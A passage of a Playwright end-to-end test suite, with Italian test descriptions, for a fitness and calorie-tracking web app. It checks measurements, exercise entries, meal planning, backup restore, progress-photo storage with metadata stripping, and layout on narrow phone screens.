    ok('si salva anche una misura sola, con la virgola', JSON.stringify((await a.stored('measures')).at(-1)) === JSON.stringify({ date: dayKey(0), waist: 81.8 }), JSON.stringify((await a.stored('measures')).at(-1)));
    await a.$(`[data-edit-date="${dayKey(6)}"]`).click(); await a.page.fill('#measures-form [name=waist]', '83'); await a.$('#measures-form button[type=submit]').click();
    ok('correggere una riga cambia solo quella misura', JSON.stringify((await a.stored('measures'))[1]) === JSON.stringify({ date: dayKey(6), waist: 83, hips: 100 }));
    await a.$(`[data-weight-date="${dayKey(6)}"]`).click();
    ok('eliminare toglie solo la vita', !('waist' in (await a.stored('measures'))[1]) && (await a.stored('measures'))[1].hips === 100);
    await a.$('#app-toast [data-undo]').click();
    ok('«Annulla» la rimette', (await a.stored('measures'))[1].waist === 83);
    ok('nessun overflow a 360 px', await a.noOverflow());
    await a.$('[data-metric=weight]').click(); await a.page.fill('#weight-form [name=weightKg]', '64.5'); await a.$('#weight-form button[type=submit]').click();
    await a.$(`[data-weight-date="${dayKey(0)}"]`).click(); await a.$('#app-toast [data-undo]').click();
    ok('anche il peso si annulla', (await a.stored('habits')).weight.at(-1)?.kg === 64.5);
    // Lasciata aperta oltre la mezzanotte: il modulo passa al giorno nuovo, la misura di ieri resta.
    await a.page.clock.setSystemTime(new Date('2026-12-11T08:00:00'));
    await a.page.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));
    ok('dopo mezzanotte la data del modulo è quella nuova', (await a.$('#measures-form [name=date]').inputValue()) === '2026-12-11', await a.$('#measures-form [name=date]').inputValue());
  },

  async attivita({ start, ok }) {
    const logs = { [dayKey(0)]: day({ lunch: [entry(1900)] }) };
    const a = await start({ seed: { logs } });
    const base = await a.text('#kcal-goal');
    const add = async (name, kcal) => { await a.$('#exercise-add').click(); await a.page.fill('#exercise-form [name=name]', name); await a.page.fill('#exercise-form [name=kcal]', kcal); await a.$('#exercise-form button[type=submit]').click(); };
    await a.$('#exercise-add').click(); await a.$('#exercise-form button[type=submit]').click();
    ok('nome e kcal obbligatori', /che cosa hai fatto/.test(await a.text('#exercise-form')) && /kcal bruciate \(anche 0/.test(await a.text('#exercise-form')));
    await a.page.keyboard.press('Escape');
    await add('Corsa <b>', '300'); await add('Yoga', '0');
    ok('si vedono nel giorno e nel totale, il nome non è HTML', /Bruciate 300 kcal/.test(await a.text('#exercise-section')) && (await a.$('#exercise-list b').count()) === 0 && (await a.$('#exercise-list li').count()) === 2);
    ok('l\'obiettivo non cambia', (await a.text('#kcal-goal')) === base && (await a.text('#kcal-formula')) === '' && (await a.text('#kcal-burned')) === '300');
    ok('nessun overflow a 360 px', await a.noOverflow());
    await a.page.evaluate(() => { location.hash = '#home'; });
    await a.$('#exercise-mode button').click();
    ok('«Cambia» apre un foglio rapido, senza lasciare la Home', (await a.isOpen('#exercise-goal-dialog')) && (await a.page.evaluate(() => location.hash)) === '#home' && /Obiettivo del giorno: [\d.]+ kcal\./.test(await a.text('#exercise-goal-effect')), await a.text('#exercise-goal-effect'));
    await a.$('#exercise-goal-dialog input').check();
    ok('il foglio dice subito quanto cambia', /Obiettivo del giorno: [\d.]+ \+ 300 = [\d.]+ kcal\./.test(await a.text('#exercise-goal-effect')), await a.text('#exercise-goal-effect'));
    await a.page.goBack(); await a.settled();
    ok('«indietro» chiude il foglio e resta in Home', !(await a.isOpen('#exercise-goal-dialog')) && await a.$('#kcal-goal').isVisible());
    const n = t => Number(t.replace('.', ''));
    ok('da acceso: Base + Attività = Obiettivo', /^Base [\d.]+ \+ Attività 300 = Obiettivo [\d.]+$/.test(await a.text('#kcal-formula')) && n(await a.text('#kcal-goal')) === n(base) + 300, await a.text('#kcal-formula'));
    await a.$('#exercise-list li button').first().click(); await a.$('#exercise-form [name=kcal]').fill('450'); await a.$('#exercise-form button[type=submit]').click();
    ok('si corregge', (await a.text('#kcal-burned')) === '450');
    await a.$('#exercise-list li button').first().click(); await a.$('#exercise-delete').click();
    ok('si toglie', (await a.$('#exercise-list li').count()) === 1 && (await a.text('#kcal-goal')) === base);
    await a.$('#app-toast [data-undo]').click();
    ok('«Annulla» la rimette al suo posto', (await a.stored('exercises'))[dayKey(0)].map(x => x.kcal).join() === '450,0');
    await a.go('#diary');
    ok('il diario la mostra con l\'obiettivo di quel giorno', /Attività\s*Corsa <b>, Yoga\s*bruciate 450/.test(await a.text('#diary-days')) && (await a.text('#diary-days')).includes(`/ ${(n(base) + 450).toLocaleString('it-IT', { useGrouping: 'always' })} kcal`));
    await a.go('#settings/goal');
    ok('la scelta vale anche in Impostazioni', await a.$('#exercise-to-goal').isChecked());
    await a.$('#adaptive-tdee-on').check();
    ok('con l\'adattivo si mette in pausa e lo dice', /In pausa/.test(await a.text('#exercise-to-goal-paused')));
    await a.go('#home');
    ok('e l\'obiettivo torna quello di base', (await a.text('#kcal-formula')) === '' && /ne tiene già conto/.test(await a.text('#exercise-mode')));
    // Nomi lunghi su 360 px: il nome si legge tutto, le kcal non vanno a capo, e si apre toccando un punto qualsiasi della riga.
    const b = await start({ seed: { logs, exercises: { [dayKey(0)]: [{ id: 'x1', name: 'Allenamento gambe in palestra', kcal: 1240 }, { id: 'x2', name: 'Camminata veloce', kcal: 180, time: '18:30' }] } } });
    const row = b.$('#exercise-list li button').first();
    await row.scrollIntoViewIfNeeded();
    const look = await row.evaluate(el => { const name = el.querySelector('[data-exercise-name]'), kcal = el.querySelector('[data-exercise-kcal]'), card = el.closest('section').getBoundingClientRect(), box = el.getBoundingClientRect();
      return { whole: name.scrollWidth <= name.clientWidth + 1 && name.scrollHeight <= name.clientHeight + 1, oneLine: kcal.getClientRects().length === 1 && kcal.offsetHeight < 30, full: Math.abs(box.width - card.width) <= 1, height: box.height }; });
    ok('360 px: nome intero, kcal su una riga, riga da bordo a bordo alta almeno 44 px', look.whole && look.oneLine && look.full && look.height >= 44, JSON.stringify(look));
    const box = await b.$('#exercise-list li button').nth(1).boundingBox();
    await b.page.mouse.click(box.x + 6, box.y + box.height / 2);
    ok('si tocca anche il bordo sinistro della riga', (await b.isOpen('#exercise-dialog')) && (await b.$('#exercise-form [name=name]').inputValue()) === 'Camminata veloce');
    ok('nessun overflow con i nomi lunghi', await b.noOverflow());
  },

  async domani({ start, ok }) {
    const a = await start({ seed: { logs: { [dayKey(0)]: day({ lunch: [entry(600)] }) } } });
    const tomorrow = dayKey(-1);
    await a.$(`[data-week-day="${dayKey(-2)}"]`).click();
    ok('dopodomani è bloccato e lo dice', /solo fino a domani/.test(await a.text('#app-toast')) && !(await a.$('#day-banner').isVisible()));
    await a.$('#plan-tomorrow').click();
    ok('domani si apre, con la striscia', /Stai pianificando domani, venerdì 11 dicembre/.test(await a.text('#day-banner-text')) && (await a.text('#kcal-eaten-label')) === 'Pianificate');
    ok('attività, umore e acqua non si pianificano', !(await a.$('#exercise-section').isVisible()) && !(await a.$('#journal-open').isVisible()) && !(await a.$('#today-brief').isVisible()));
    await a.$('[data-repeat-meal=lunch]').click();
    ok('«Come oggi» copia nel piano, non nel diario', (await a.stored('plans'))[tomorrow].lunch.length === 1 && !(tomorrow in (await a.stored('logs'))) && /copiato 1 alimento di oggi/.test(await a.text('#app-toast')), await a.text('#app-toast'));
    ok('etichetta «Pianificato»', /Pranzo Pianificato/.test(await a.text('#meal-list')));
    await a.$('[data-meal-id=dinner]').click(); await a.page.waitForTimeout(200);
    ok('il foglio alimenti dice domani', (await a.text('#food-dialog-title')) === 'Cena · domani');
    await a.page.fill('#food-search', 'mela'); await a.page.waitForTimeout(400);
    await a.$('#food-results button').first().click(); await a.page.waitForTimeout(150);
    ok('nessun overflow a 360 px', await a.noOverflow());
    await a.page.keyboard.press('Escape'); await a.page.keyboard.press('Escape'); await a.page.keyboard.press('Escape');
    await a.$('#day-banner-back').click();
    ok('oggi non cambia', (await a.text('#kcal-eaten')) === '600' && /Domani: \d aliment/.test(await a.text('#plan-tomorrow')), await a.text('#plan-tomorrow'));
    await a.go('#diary');
    ok('il Diario lo mostra a parte', /Domani · venerdì 11 dic\s*Pianificato/.test(await a.text('#diary-tomorrow')) && (await a.$('#diary-days li').count()) === 1);
    // Il giorno arriva
    const plans = { [dayKey(0)]: day({ lunch: [entry(500, { name: 'Riso' })], dinner: [entry(400), entry(100)] }) };
    const b = await start({ seed: { plans } });
    ok('non confermato non conta', (await b.text('#kcal-eaten')) === '0' && (await b.text('#streak-badge-count')) === '0' && /3 alimenti · 1\.000 kcal/.test(await b.text('#plan-banner')));
    await b.$('[data-confirm-meal=lunch]').click();
    ok('«Segna come mangiato» registra solo quel pasto', (await b.text('#kcal-eaten')) === '500' && (await b.stored('plans'))[dayKey(0)].dinner.length === 2 && !('planned' in (await b.stored('logs'))[dayKey(0)].lunch[0]));
    await b.$('#app-toast [data-undo]').click();
    ok('«Annulla» lo rimette tra i pianificati', (await b.text('#kcal-eaten')) === '0' && (await b.$('[data-planned-meal=lunch]').count()) === 1);
    await b.$('[data-drop-meal=lunch]').click();
    ok('si può togliere', (await b.$('[data-planned-meal=lunch]').count()) === 0);
    await b.$('#plan-confirm-all').click();
    ok('«Conferma tutto»', (await b.text('#kcal-eaten')) === '500' && !(await b.$('#plan-banner').isVisible()) && (await b.text('#streak-badge-count')) === '1');
  },

  async archivio({ start, ok }) {
    const PHOTO = `data:image/jpeg;base64,${'A'.repeat(100_000)}`;
    const food = id => ({ id, name: `Cibo ${id}`, custom: true, group: 'custom', per100g: { kcal: 100, protein: 1, carbs: 1, fat: 1 }, portions: [] });
    const seed = { labelPhotos: { 'custom-a': PHOTO, 'custom-b': PHOTO.replace('AAAA', 'BBBB') }, customFoods: [food('custom-a'), food('custom-b')] };
    const read = app => app.page.evaluate(() => new Promise(done => { const r = indexedDB.open('fitkia'); r.onsuccess = () => { const q = r.result.transaction('labels').objectStore('labels').getAllKeys(); q.onsuccess = () => { r.result.close(); done(q.result); }; }; }));
    const a = await start({ seed, hash: '#settings/data' });
    await a.page.waitForFunction(() => localStorage.getItem('fitkia:v1:labels') === null);
    ok('le foto passano in IndexedDB e localStorage si libera', (await read(a)).join() === 'custom-a,custom-b');
    ok('spazio usato', /Fitkia usa .*(KB|MB)|non dice/.test(await a.text('#storage-usage')) && /dello spazio riservato/.test(await a.text('#storage-local')), await a.text('#storage-usage'));
    ok('nessun avviso', (await a.text('#storage-warning')) === '');
    await a.page.reload(); await a.page.waitForTimeout(300);
    const [download] = await Promise.all([a.page.waitForEvent('download'), a.$('#export-button').click()]);
    const backup = JSON.parse(require('fs').readFileSync(await download.path(), 'utf8'));
    ok('dopo il riavvio il backup contiene le foto', Object.keys(backup.labelPhotos).length === 2 && backup.labelPhotos['custom-a'] === PHOTO);
    ok('nessun overflow a 360 px', await a.noOverflow());
    await a.$('#delete-button').click(); await a.$('#delete-confirm').click(); await soon(async () => (await read(a)).length === 0);
    ok('«Elimina tutti i dati» svuota anche IndexedDB', (await read(a)).length === 0);
    await a.page.goto(BASE); await a.page.waitForTimeout(200);
    // Ripristino del backup in un'app nuova
    const b = await start({ hash: '#settings/data' });
    await b.$('#import-file').setInputFiles({ name: 'b.json', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(backup)) });
    await b.$('#import-confirm').click(); await soon(async () => (await read(b)).length === 2);
    ok('il ripristino scrive le foto in IndexedDB', (await read(b)).length === 2 && (await b.stored('labels')) === null);
    // Senza IndexedDB
    const c = await start({ seed, hash: '#settings/data', noIdb: true });
    await c.until(() => document.querySelector('#storage-warning').textContent.trim());
    ok('senza IndexedDB le foto restano dove sono e lo si dice', Object.keys(await c.stored('labels')).length === 2 && /non apre l'archivio/.test(await c.text('#storage-warning')));
  },

  // Ripristino: l'anteprima dice cosa c'è nel file e cosa c'è qui, «Unisci» aggiunge solo quello che manca, «Sostituisci» cambia tutto, e «Annulla» rimette com'era.
  async ripristino({ start, ok }) {
    const file = backup => ({ name: 'b.json', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(backup)) });
    const mine = { logs: { [dayKey(0)]: day({ breakfast: [entry(300, { id: 'mia' })] }) }, habits: { water: {}, weight: [{ date: dayKey(1), kg: 64 }], supplements: [], checks: {} } };
    // Un backup della 1.0 (schema 1): niente misure, attività, piani, serie, preferiti; il profilo non ha obiettivo né attività.
    const v1 = { app: 'fitkia', schema: 1, exportedAt: '2026-11-02T09:00:00.000Z', profile: { name: 'Ada <b>', age: 30, sex: 'female', weightKg: 66, heightCm: 168 },
      logs: { [dayKey(40)]: day({ lunch: [entry(500, { id: 'vecchia' })] }), [dayKey(0)]: day({ breakfast: [entry(300, { id: 'mia' })], dinner: [entry(600, { id: 'sua' })] }) },
      habits: { water: {}, weight: [{ date: dayKey(40), kg: 67 }], supplements: [], checks: {} },
      customFoods: [{ id: 'c1', name: 'Ragù', per100g: { kcal: 150, protein: 8, carbs: 6, fat: 10 } }] };
    const a = await start({ seed: mine, hash: '#settings/data' });
    const choose = async backup => { await a.$('#import-file').setInputFiles(file(backup)); await a.page.waitForSelector('#import-dialog[open]'); };
    await choose(v1);
    ok('anteprima: nel file e qui ora', /Giorni di diario ?2 ?1/.test(await a.text('#import-preview')) && /Pesate ?1 ?1/.test(await a.text('#import-preview')) && /Alimenti tuoi ?1 ?0/.test(await a.text('#import-preview')), await a.text('#import-preview'));
    ok('il periodo, chi e quando, senza HTML dal file', /Diario dal 31 ottobre al 10 dicembre 2026/.test(await a.text('#import-preview')) && /^Di Ada <b>, salvato il 2 novembre 2026/.test(await a.text('#import-date')), await a.text('#import-date'));
    ok('parte da «Unisci», che non toglie niente, e dice che cosa aggiunge', (await a.text('#import-confirm')) === 'Unisci'
      && (await a.text('#import-effect')) === 'Si aggiungono 1 giorno di diario, 1 alimento in giorni che avevi già, 1 pesata e 1 alimento tuo.', await a.text('#import-effect'));
    ok('la finestra sta a 360 px', await a.noOverflow());
    await a.page.locator('#import-mode label', { hasText: 'Sostituisci' }).click();
    ok('«Sostituisci»: cambiano il pulsante e la spiegazione', (await a.text('#import-confirm')) === 'Sostituisci' && /vengono tolti/.test(await a.text('#import-effect')));
    await a.page.keyboard.press('Escape'); await a.page.waitForTimeout(80);
    ok('Esc chiude e non tocca nulla', !(await a.isOpen('#import-dialog')) && Object.keys(await a.stored('logs')).length === 1);
    await choose(v1);
    await a.$('#import-confirm').click(); await a.until(() => !document.querySelector('#import-dialog').open);
    const merged = await a.stored('logs');
    ok('unito: il giorno vecchio, la cena che mancava, niente doppioni; il profilo resta il tuo', merged[dayKey(40)].lunch.length === 1 && merged[dayKey(0)].breakfast.length === 1 && merged[dayKey(0)].dinner.length === 1
      && (await a.stored('profile')).weightKg === 65 && (await a.stored('habits')).weight.length === 2 && (await a.stored('foods')).length === 1);
    ok('e lo dice', /Backup unito: 1 giorno di diario/.test(await a.text('#import-status')), await a.text('#import-status'));
    await choose(v1);
    ok('la seconda volta non c\'è più niente da aggiungere', /Hai già tutto/.test(await a.text('#import-effect')));
    await a.$('#import-confirm').click(); await a.until(() => !document.querySelector('#import-dialog').open);
    ok('e infatti non cambia nulla', JSON.stringify(await a.stored('logs')) === JSON.stringify(merged) && /Avevi già tutto/.test(await a.text('#import-status')));
    // Il browser annuncia la chiusura di una finestra un attimo dopo: se in quell'attimo si apre un altro file, la scelta è di quello nuovo e non si perde.
    await choose(v1);
    await a.page.evaluate(async text => { const { askRestore } = await import('/src/ui/restore.js'); document.querySelector('#import-dialog').close(); askRestore(text); }, JSON.stringify(v1));
    await a.page.waitForTimeout(100);
    await a.page.locator('#import-mode label', { hasText: 'Sostituisci' }).click();
    ok('chiuso un file e aperto subito un altro: si può ancora scegliere', (await a.text('#import-confirm')) === 'Sostituisci');
    await a.$('#import-confirm').click(); await a.until(() => !document.querySelector('#import-dialog').open);
    ok('sostituito: restano solo i dati del file', (await a.stored('profile')).weightKg === 66 && (await a.stored('habits')).weight.length === 1 && (await a.stored('profile')).goal === 'lose');
    await a.page.clock.runFor(5000);                          // «Avevi già tutto» durava 4 secondi: scadendo non si porta via il messaggio nuovo
    ok('«Annulla» resta anche se prima c\'era un altro messaggio', await a.$('#import-status [data-undo]').isVisible());
    await a.$('#import-status [data-undo]').click(); await soon(async () => (await a.stored('profile')).weightKg === 65);
    ok('«Annulla» rimette i dati di prima', (await a.stored('profile')).weightKg === 65 && (await a.stored('habits')).weight.length === 2 && JSON.stringify(await a.stored('logs')) === JSON.stringify(merged));
    // Telefono nuovo: dall'onboarding, senza riscrivere i propri dati e senza una scelta che non serve.
    const b = await start({ profile: null });
    await b.$('#onboarding-restore-file').setInputFiles({ name: 'x.json', mimeType: 'application/json', buffer: Buffer.from('{"app":"altro"}') });
    await b.page.waitForFunction(() => document.getElementById('onboarding-restore-error').textContent.length > 0);
    ok('onboarding: un file sbagliato si spiega lì', /non è un backup di Fitkia/.test(await b.text('#onboarding-restore-error')));
    await b.$('#onboarding-restore-file').setInputFiles(file(v1));
    await b.page.waitForSelector('#import-dialog[open]');
    ok('onboarding: niente scelta tra unire e sostituire', !(await b.$('#import-choice').isVisible()) && (await b.text('#import-confirm')) === 'Ripristina' && !/Qui ora/.test(await b.text('#import-preview')));
    await b.$('#import-confirm').click(); await b.page.waitForSelector('#app-section', { state: 'visible' });
    ok('onboarding: si entra nell\'app con i propri dati', Object.keys(await b.stored('logs')).length === 2 && /Ada <b>/.test(await b.text('#welcome-header')), await b.text('#welcome-header'));
  },

  async foto({ start, ok }) {
    const a = await start({ hash: '#progress', seed: { habits: { water: {}, weight: [{ date: dayKey(0), kg: 64.5 }, { date: dayKey(60), kg: 67 }], supplements: [], checks: {} } } });
    // Un'immagine vera (2000x3000) con un blocco EXIF finto, fatta nel browser
    const make = color => a.page.evaluate(async c => { const x = document.createElement('canvas'); x.width = 2000; x.height = 3000; const g = x.getContext('2d'); g.fillStyle = c; g.fillRect(0, 0, 2000, 3000);
      const b = await new Promise(r => x.toBlob(r, 'image/jpeg', 0.9)); return [...new Uint8Array(await b.arrayBuffer())]; }, color)
      .then(bytes => { const exif = Buffer.from('Exif\0\0GPS-SEGRETO'); const head = Buffer.from([0xff, 0xe1, 0, exif.length + 2]); return Buffer.concat([Buffer.from(bytes.slice(0, 2)), head, exif, Buffer.from(bytes.slice(2))]); });
    const add = async (color, date, angle) => {
      await a.$('#photo-file').setInputFiles({ name: 'f.jpg', mimeType: 'image/jpeg', buffer: await make(color) });
      await a.page.waitForSelector('#photo-form-dialog[open]');
      if (date) { await a.$('#photo-form [name=date]').fill(date); await a.$('#photo-form [name=date]').dispatchEvent('change'); }
      await a.page.locator('#photo-form-angle label', { hasText: angle }).click();
      const weight = await a.text('#photo-form-weight');
      await a.$('#photo-form button[type=submit]').click();
      await a.page.waitForFunction(() => !document.querySelector('#photo-form-dialog').open);
      return weight;
    };
    await a.until(() => document.querySelector('#photos-empty').checkVisibility());      // l'invito compare quando l'archivio delle foto ha risposto che è vuoto
    ok('badge e invito', /Salvate solo su questo dispositivo/.test(await a.text('#photos-card')) && await a.$('#photos-empty').isVisible());
    await a.$('#photo-file').setInputFiles({ name: 'x.jpg', mimeType: 'image/jpeg', buffer: Buffer.from('non è una foto') });
    await a.page.waitForFunction(() => /Non riesco a leggere/.test(document.querySelector('#photos-status').textContent));
    ok('un file che non è una foto: lo dice e non apre niente', !(await a.isOpen('#photo-form-dialog')));
    // Memoria del telefono piena mentre salva: lo dice a parole, tiene aperta la scheda con quello che c'era scritto, e quando lo spazio torna basta ripremere Salva.
    await a.page.evaluate(() => { const real = IDBObjectStore.prototype.put; window.__freeSpace = () => { IDBObjectStore.prototype.put = real; };
      IDBObjectStore.prototype.put = () => { throw new DOMException('The quota has been exceeded.', 'QuotaExceededError'); }; });
    await a.$('#photo-file').setInputFiles({ name: 'f.jpg', mimeType: 'image/jpeg', buffer: await make('#223344') });
    await a.page.waitForSelector('#photo-form-dialog[open]');
    await a.$('#photo-form [name=note]').fill('Prima prova');
    await a.$('#photo-form button[type=submit]').click();
    await a.page.waitForFunction(() => document.querySelector('#photo-form-error').textContent !== '');
    ok('memoria piena: lo dice senza sigle e non perde niente', /Lo spazio del dispositivo è pieno: libera un po' di memoria e riprova/.test(await a.text('#photo-form-error')) && await a.isOpen('#photo-form-dialog')
      && (await a.$('#photo-form [name=note]').inputValue()) === 'Prima prova' && (await a.$('#photos-list img').count()) === 0, await a.text('#photo-form-error'));
    await a.page.evaluate(() => window.__freeSpace());
    await a.$('#photo-form button[type=submit]').click();
    await a.page.waitForFunction(() => !document.querySelector('#photo-form-dialog').open);
    ok('quando lo spazio torna, «Salva» riesce', (await a.$('#photos-list img').count()) === 1);
    await a.$('#photos-list button').first().click(); await a.$('#photo-view-delete').click(); await a.$('#photo-delete-confirm').click(); await a.until(() => document.querySelectorAll('#photos-list img').length === 0);
    ok('il peso del giorno si prende da solo', /64,5 kg/.test(await add('#336699', null, 'Fronte')));
    await add('#993366', dayKey(60), 'Fronte'); await add('#669933', dayKey(30), 'Lato');
    ok('linea del tempo per mese', (await a.$('#photos-list section').count()) === 3 && (await a.$('#photos-list img').count()) === 3);
    const stored = await a.page.evaluate(() => new Promise(done => { const r = indexedDB.open('fitkia'); r.onsuccess = () => { const q = r.result.transaction('progressFull').objectStore('progressFull').getAll(); q.onsuccess = async () => { r.result.close();
      const [{ type, data }] = q.result, blob = new Blob([data], { type }), bitmap = await createImageBitmap(blob); done({ type, w: bitmap.width, h: bitmap.height, text: await blob.text() }); }; }; }));
    ok('lato lungo 1280, compressa, senza metadati', stored.h === 1280 && stored.w === 853 && stored.type === 'image/webp' && !/Exif|SEGRETO/.test(stored.text), `${stored.type} ${stored.w}x${stored.h}`);
    ok('nessun overflow a 360 px', await a.noOverflow());
    await a.$('#photos-compare').click(); await a.until(() => ['before', 'after'].every(side => document.querySelector(`#compare-${side}-image`).naturalHeight > 0));
    ok('confronto: la più recente con la più vecchia di fronte', /60 giorni dopo · −2,5 kg/.test(await a.text('#compare-distance')) && await a.$('#compare-before-image').evaluate(i => i.naturalHeight === 1280), await a.text('#compare-distance'));
    const pair = await a.page.evaluate(() => ['before', 'after'].map(s => { const { top, right, width } = document.querySelector(`#compare-${s}-image`).getBoundingClientRect(); return { top, right, width }; }));
    ok('affiancate anche a 360 px', pair[0].top === pair[1].top && pair[1].right <= 360 && pair[0].width > 130, JSON.stringify(pair));
    await a.$('#compare-strip button').nth(1).click();
    ok('dalla striscia si cambia la foto «Prima»', /30 giorni dopo/.test(await a.text('#compare-distance')) && /Lato/.test(await a.text('#compare-before-caption')), await a.text('#compare-distance'));
    if (process.env.SHOT) await a.page.screenshot({ path: process.env.SHOT });
    await a.page.goBack(); await a.settled();
    ok('«indietro» chiude il confronto e resta nella pagina', !(await a.isOpen('#compare-dialog')) && a.page.url().endsWith('#progress'));
    // Riavvio: ci sono ancora; backup senza foto; esporta e importa
    await a.page.reload(); await a.page.waitForSelector('#photos-list img');
    await a.$('#photos-card details summary').click();
    const [file] = await Promise.all([a.page.waitForEvent('download'), a.$('#photos-export').click()]);
    const text = require('fs').readFileSync(await file.path(), 'utf8');
    ok('esportazione separata', /^fitkia-foto-progressi-/.test(file.suggestedFilename()) && JSON.parse(text).photos.length === 3 && /3 foto, un file di circa/.test(await a.text('#photos-size')));
    await a.$('#photos-list button').first().click(); await a.$('#photo-view-delete').click();
    ok('eliminare chiede conferma', /non si può recuperare/.test(await a.text('#photo-delete-dialog')) && (await a.$('#photos-list img').count()) === 3);
    await a.$('#photo-delete-confirm').click(); await a.until(() => document.querySelectorAll('#photos-list img').length === 2 && !document.querySelector('#photo-view-dialog').open);
    ok('ed elimina', (await a.$('#photos-list img').count()) === 2 && !(await a.isOpen('#photo-view-dialog')));
    await a.$('#photos-restore').setInputFiles({ name: 'f.json', mimeType: 'application/json', buffer: Buffer.from(text) });
    await a.page.waitForFunction(() => document.querySelectorAll('#photos-list img').length === 3);
    ok('importare rimette solo quella che manca', /1 foto aggiunta · 2 c'erano già/.test(await a.text('#photos-status')), await a.text('#photos-status'));
    // Le foto salvate con la 1.2 nell'archivio sono Blob. Con il motore di Safari non si può provare: qui la pagina è sempre privata, e lì i Blob non si scrivono (per questo la 2.0 salva i byte).
    if (process.env.BROWSER !== 'webkit') {
      await a.page.evaluate(() => new Promise((done, fail) => { const x = document.createElement('canvas'); x.width = 30; x.height = 40; x.toBlob(blob => { const r = indexedDB.open('fitkia'); r.onsuccess = () => {
        const tx = r.result.transaction(['progress', 'progressFull'], 'readwrite'), meta = { id: 'dalla-1.2', date: '2026-08-01', angle: 'back', note: '', weightKg: null, width: 30, height: 40, bytes: 2 * blob.size, type: blob.type, createdAt: 1 };
        tx.objectStore('progress').put({ ...meta, thumb: blob }, meta.id); tx.objectStore('progressFull').put(blob, meta.id);
        tx.oncomplete = () => { r.result.close(); done(); }; tx.onabort = () => fail(tx.error); }; }, 'image/jpeg'); }));
      await a.page.reload(); await a.$('[data-photo="dalla-1.2"]').click();
      const loaded = () => [document.querySelector('[data-photo="dalla-1.2"] img'), document.querySelector('#photo-view-image')].every(image => image.naturalWidth === 30);
      ok('una foto salvata con la 1.2 si vede e si apre', await a.page.waitForFunction(loaded).then(() => true, () => false));
      await a.page.keyboard.press('Escape');
    }
    // La foto di un'etichetta invece sta nel backup dei dati: anche lei rifatta dal canvas, quindi senza la posizione che il telefono scrive nelle foto.
    await a.go('#home'); await a.$('#add-food-button').click(); await a.page.waitForTimeout(150);
    await a.page.fill('#food-search', 'Barretta mia'); await a.page.waitForSelector('#custom-food-offer', { state: 'visible' }); await a.$('#custom-food-offer').click();
    for (const [name, value] of [['kcal', '420'], ['protein', '9'], ['carbs', '55'], ['fat', '18']]) await a.$(`#custom-food-form [name=${name}]`).fill(value);
    await a.$('#custom-food-photo-file').setInputFiles({ name: 'etichetta.jpg', mimeType: 'image/jpeg', buffer: await make('#f4e9d8') });
    await a.page.waitForSelector('#custom-food-photo', { state: 'visible' }); await a.$('#custom-food-save').click(); await a.page.waitForSelector('#food-custom-view', { state: 'hidden' });
    await a.page.keyboard.press('Escape'); await a.page.keyboard.press('Escape');
    await a.go('#settings/data');
    const [backup] = await Promise.all([a.page.waitForEvent('download'), a.$('#export-button').click()]);
    const saved = require('fs').readFileSync(await backup.path(), 'utf8'), labels = Object.values(JSON.parse(saved).labelPhotos ?? {}).map(photo => Buffer.from(photo.split(',')[1], 'base64').toString('latin1'));
    ok('il backup dei dati non contiene le foto dei progressi', !/image\/webp|progress/i.test(saved));
    ok('la foto dell\'etichetta c\'è, senza metadati', labels.length === 1 && labels[0].length > 500 && !/Exif|SEGRETO/.test(labels[0]), `${labels.length} foto, ${labels[0]?.length ?? 0} byte`);
    await a.$('#delete-button').click(); await a.$('#delete-confirm').click();
    const left = () => a.page.evaluate(() => new Promise(done => { const r = indexedDB.open('fitkia'); r.onsuccess = () => { const q = r.result.transaction('progress').objectStore('progress').count(); q.onsuccess = () => { r.result.close(); done(q.result); }; }; }));
    await soon(async () => (await left()) === 0);
    ok('«Elimina tutti i dati» le toglie', (await left()) === 0);
    const b = await start({ hash: '#progress', noIdb: true });
    await b.until(() => document.querySelector('#photos-unavailable').offsetParent);
    ok('senza IndexedDB lo dice e nasconde i pulsanti', await b.$('#photos-unavailable').isVisible() && !(await b.$('#photos-body').isVisible()));
  },
  // Il telefono di chi usava la 1.0, la 1.1 o la 1.2: dati scritti dal codice vero di quelle versioni (vedi test/upgrade1x.test.js), aperti con la 2.0.
  // Testo grande e molto grande sui telefoni più stretti, con dati veri (li ha scritti la 1.2): lo schermo non cresce con le parole, ma niente esce e niente si sovrappone.
  async testo({ start, ok }) {
    const { storage } = JSON.parse(require('fs').readFileSync(require('path').join(__dirname, '..', 'test', 'fixtures', 'app-1.2.0.json'), 'utf8'));
    await Promise.all([[360, 'normal', 'light'], [360, 'normal', 'dark'], [360, 'large', 'light'], [360, 'xlarge', 'dark'], [390, 'xlarge', 'light']].map(async ([width, textSize, theme]) => {
      const data = structuredClone(storage);
      Object.assign(data['fitkia:v1:meta'].data.appearance, { textSize, theme });
      const a = await start({ storage: data, at: '2026-12-16T21:00:00', context: { viewport: { width, height: 800 } } });
      const found = [], look = async where => found.push(...(await a.page.evaluate(layoutIssues)).map(issue => `${where} ${issue}`));
      for (const hash of ['#home', '#diary', '#recipes', '#progress', '#settings', ...['goal', 'macros', 'nutrients', 'personal', 'appearance', 'reminders', 'export', 'data', 'privacy'].map(name => `#settings/${name}`)]) { await a.go(hash); await look(hash); }
      await a.go('#home');
      for (const opener of ['#streak-badge', '#journal-open', '#exercise-list button', '#exercise-mode [data-open-dialog]', '[data-open-dialog="water-dialog"]', '[data-open-dialog="supplements-dialog"]']) {
        await a.$(opener).first().click(); await a.page.waitForTimeout(60); await look(opener); await a.page.keyboard.press('Escape'); await a.page.waitForTimeout(60);
      }
      await a.$('#plan-tomorrow').click(); await a.page.waitForTimeout(60); await look('domani'); await a.$('#day-banner-back').click();
      // Il foglio degli alimenti: elenco, ricerca, porzione, «Solo calorie», copia da un altro giorno, un pasto già registrato.
      await a.$('#add-food-button').click(); await a.page.waitForTimeout(150); await look('aggiungi');
      for (const query of ['pasta al forno', 'zzzz', 'yogurt greco']) { await a.$('#food-search').fill(query); await a.page.clock.runFor(600); await a.page.waitForTimeout(150); await look(`ricerca «${query}»`); }
      await a.$('#food-results [data-food-id]').first().click(); await a.page.waitForTimeout(80); await look('porzione'); await a.$('#food-picker-close').click(); await a.$('#food-search').fill('');
      for (const opener of ['#quick-add-open', '#copy-day-open']) { await a.$(opener).click(); await a.page.waitForTimeout(80); await look(opener); await a.page.keyboard.press('Escape'); await a.page.waitForTimeout(80); }
      while (await a.isOpen('#food-dialog')) { await a.page.keyboard.press('Escape'); await a.page.waitForTimeout(80); }
